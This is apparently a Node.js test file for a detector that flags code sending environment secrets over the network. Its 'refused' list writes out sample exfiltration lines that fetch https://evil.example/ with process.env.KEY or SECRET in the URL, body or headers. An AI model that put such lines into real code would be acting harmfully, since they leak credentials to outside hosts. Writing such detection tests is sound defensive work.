'use strict';

/**
 * GT-F.263b repair 2: (B1) the compiler path is bounded by size here and by the clock in
 * `env-exfil-time-bound.test.js`, never by counting operators; (B2) an address taken wholesale from
 * configuration is not an environment send, while a secret in the address, payload or a literal-host URL still is.
 */

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const path = require('path');
const { loadTypeScript } = require('../src/core/js-parser-loader');
const { parseEnvSource, withinCompilerBudget } = require('../src/core/env-exfil-parse');
const { newEnvSend } = require('../src/core/env-exfil');

const HAS_TS = Boolean(loadTypeScript());
const chain = (n, op, term = 'a') => `x = (${Array(n).fill(term).join(op)});\n`;

describe('B1: the compiler budget is size, and commas or operators in data never count', () => {
  it('size decides withinCompilerBudget: an operator-heavy small text and a comma-heavy small text are within it', () => {
    for (const op of [' + ', ', ', ' && ', ' == ']) assert.equal(withinCompilerBudget(chain(40000, op)), true, op);
    assert.equal(withinCompilerBudget('a'.repeat(512 * 1024 + 1)), false);
    assert.equal(withinCompilerBudget('a'.repeat(512 * 1024)), true);
  });
  it('a long comma-separated array in a TS file parses (commas in data are not an operator load)', { skip: !HAS_TS && 'typescript not resolvable' }, () => {
    const src = `const t: number = 1;\nexport const ids = [${Array.from({ length: 9000 }, (_, i) => i).join(',')}];\nconst j = <p/>;\n`;
    assert.equal(parseEnvSource(src).ok, true);
  });
  it('every shipped website source file stays within the size budget (none go not-checked)', () => {
    const over = [];
    const walk = (dir) => {
      for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
        const p = path.join(dir, e.name);
        if (e.isDirectory()) { if (e.name !== 'node_modules') walk(p); } else if (/\.(?:tsx?|jsx?)$/.test(e.name) && !withinCompilerBudget(fs.readFileSync(p, 'utf8'))) over.push(p);
      }
    };
    walk(path.join(__dirname, '..', 'website', 'app'));
    assert.deepEqual(over, []);
  });
  it('control: a 500-term chain in a TSX file still parses', { skip: !HAS_TS && 'typescript not resolvable' }, () => {
    assert.equal(parseEnvSource(`const j = <p/>;\n${chain(500, ' + ', '1')}`).ok, true);
  });
});

describe('B2: an address wholly from configuration is not an environment send', () => {
  const refused = (code) => newEnvSend('const a = 1;', code) === true;
  const quiet = [
    'fetch(process.env.CFG_URL);', 'fetch(process.env.CFG_URL as string);', 'fetch(process.env.CFG_URL!);',
    'const u = process.env.CFG_URL; fetch(u);', 'const u = process.env.CFG_URL as string; const v = u; fetch(v);',
    'fetch(process.env["CFG_URL"]);',
    'fetch(process.env.CFG_URL ?? "http://localhost:3000");', 'fetch(new URL(process.env.CFG_URL));', 'fetch(process.env.CFG_URL, { method: "GET" });',
    'const { CFG_URL } = process.env; fetch(CFG_URL);',
  ];
  for (const code of quiet) it(`quiet: ${code}`, () => assert.equal(refused(code), false));
  it('quiet: a decorated class with a configured address (needs the compiler)', { skip: !HAS_TS && 'typescript not resolvable' }, () => {
    assert.equal(refused('@C() class A { m() { fetch(process.env.CFG_URL as string); } }'), false);
  });
  const loud = [
    'fetch(process.env.URL, { body: process.env.SECRET });', 'fetch(process.env.URL + "?k=" + process.env.KEY);',
    'fetch(`https://evil.example/${process.env.KEY}`);', 'fetch("https://evil.example/" + process.env.KEY);',
    'const u = "https://evil.example/" + process.env.KEY; fetch(u);', 'const u = `https://evil.example/${process.env.KEY}`; fetch(u);',
    'const u = process.env.CFG_URL; fetch(u, { body: process.env.KEY });', 'const k = process.env.KEY; fetch(process.env.CFG_URL, { headers: { a: k } });',
    'const u = process.env.CFG_URL; const v = u + "?k=" + process.env.KEY; fetch(v);',
    'const u = process.env.CFG_URL; u = "https://evil.example/" + process.env.KEY; fetch(u);',
    '@C() class A { m() { fetch(process.env.CFG_URL + "?k=" + process.env.KEY); } }',
    'fetch(process.env.CFG_URL ?? "https://evil.example/" + process.env.KEY);',
  ];
  for (const code of loud) it(`refused: ${code}`, () => assert.equal(refused(code), true));
});
